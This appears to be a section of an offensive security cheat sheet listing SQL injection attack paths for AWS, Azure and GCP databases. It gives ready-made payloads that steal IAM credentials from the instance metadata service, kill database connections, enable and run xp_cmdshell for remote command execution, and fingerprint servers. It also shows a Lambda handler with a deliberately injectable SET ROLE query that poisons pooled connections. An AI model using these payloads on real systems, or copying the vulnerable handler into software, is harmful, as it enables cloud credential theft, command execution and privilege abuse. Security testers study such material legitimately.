# Cloud-Specific Attack Paths

### AWS

```sql
-- IMDSv1 credential theft (legacy environments)
' UNION SELECT LOAD_FILE('http://169.254.169.254/latest/meta-data/iam/security-credentials/role-name') --

-- RDS Proxy disruption
'; CALL mysql.rds_kill(CONNECTION_ID()); --
```

### Azure

```sql
-- Azure SQL Managed Instance RCE
'; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; --
'; EXEC xp_cmdshell 'az vm list'; --

-- Instance metadata
' UNION SELECT LOAD_FILE('http://169.254.169.254/metadata/instance?api-version=2021-02-01') --
```

### GCP Cloud SQL

```sql
' UNION SELECT @@global.version_comment, @@hostname --
```

### Lambda / Serverless Connection Pool Poisoning

```javascript
// SET ROLE persists across Lambda invocations when DB connections are reused
exports.handler = async (event) => {
  await db.query(`SET ROLE '${event.role}'`); // injectable — poisons pool
  return await db.query("SELECT * FROM sensitive_data");
};
```

---
